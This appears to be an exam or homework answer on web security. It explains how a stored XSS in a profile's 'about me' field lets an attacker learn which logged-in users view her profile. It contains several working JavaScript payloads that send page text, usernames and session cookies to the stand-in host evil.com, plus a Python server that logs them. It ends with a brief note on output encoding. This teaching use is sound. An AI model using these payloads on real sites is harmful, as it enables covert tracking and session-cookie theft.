# Answer to Question A: Privacy Violation via Stored XSS

## Attack Overview

Eve can exploit a **stored Cross-Site Scripting (XSS)** vulnerability to discover the usernames of users who view her profile.

## Step-by-Step Attack

### Step 1: Crafting the Malicious Payload

Eve inserts the following HTML/JavaScript into the *about me* section of her profile:

```html
<img src="https://evil.com/collect?user=" onload="fetch('https://evil.com/collect?user='+document.body.innerText)" />
```

Or, more precisely, targeting the username display element:

```html
<img src="x" onerror="
  var xhr = new XMLHttpRequest();
  xhr.open('GET', 'https://evil.com/log?u=' + encodeURIComponent(document.body.innerText), true);
  xhr.send();
"/>
```

### Step 2: How the Attack Works

1. **Alice (or any victim)** logs into her account on `friendly.com`. The page displays her username (e.g., `alice123`) prominently at the corner of the page, as described in the problem statement.

2. Alice navigates to Eve's profile page to view it.

3. The profile page loads from `friendly.com` and renders the content of Eve's *about me* section, including the malicious JavaScript.

4. Because the script executes in Alice's browser **in the context of the `friendly.com` origin**, it can read the page DOM, including the element displaying Alice's username.

5. The JavaScript sends an HTTP request to an external server controlled by Eve (`evil.com`), carrying the captured username as a URL parameter (e.g., `https://evil.com/log?u=alice123`).

6. Eve monitors her server's logs to see which usernames have viewed her profile.

### Step 3: Technical Details

The core mechanism relies on the **same-origin policy**: JavaScript embedded in a page from `friendly.com` runs with the permissions of that origin. Since the username is rendered in the DOM of a page served by `friendly.com`, the JavaScript can access it via standard DOM APIs (`document.body.innerText`, `document.querySelector()`, `document.cookie`, etc.).

The `onload`/`onerror` event handlers ensure the script executes as soon as the profile page loads, without any user interaction beyond viewing the page.

### Step 4: Eve's Server Setup

Eve sets up a simple HTTP server at `evil.com` that logs all incoming requests:

```python
# Simple logging server (conceptual)
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse

class LogHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        username = urllib.parse.parse_qs(parsed.query).get('u', ['unknown'])[0]
        with open('logs.txt', 'a') as f:
            f.write(f'{username} viewed the profile at {self.log_date}\n')
        self.send_response(204)
        self.end_headers()

HTTPServer(('', 80), LogHandler).serve_forever()
```

### Alternative Payloads

If Eve knows the structure of the HTML page, she can be more precise. For example, if the username is displayed in a `<span>` with a known class or ID:

```html
<img src="x" onerror="
  var user = document.querySelector('.username-display').textContent;
  new Image().src = 'https://evil.com/log?u=' + encodeURIComponent(user);
"/>
```

Or, since the logout button is on the same page, Eve could also extract it from `document.cookie` if session cookies are not marked with the `HttpOnly` flag:

```html
<script>
new Image().src = 'https://evil.com/log?c=' + document.cookie;
</script>
```

## Why This Violates Privacy

The platform's stated property — *"A user cannot know who visited his profile"* — is violated. Eve indirectly learns the identities of all visitors who are logged in, because:

1. The XSS payload is **stored** server-side (in Eve's about me section), so it affects every visitor without any further action from Eve.
2. The script automatically exfiltrates the visitor's identity information upon page load.
3. The victim has no way to detect this attack — the malicious script runs silently in the background.

## Mitigations (for completeness)

The fundamental fix is **output encoding** (also known as context-aware escaping) of the "about me" content when rendering it on the profile page. If `friendly.com` encoded HTML special characters (e.g., `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`) in the about-me text, the injected script would be rendered as literal text rather than being executed. This would neutralize the XSS attack entirely.
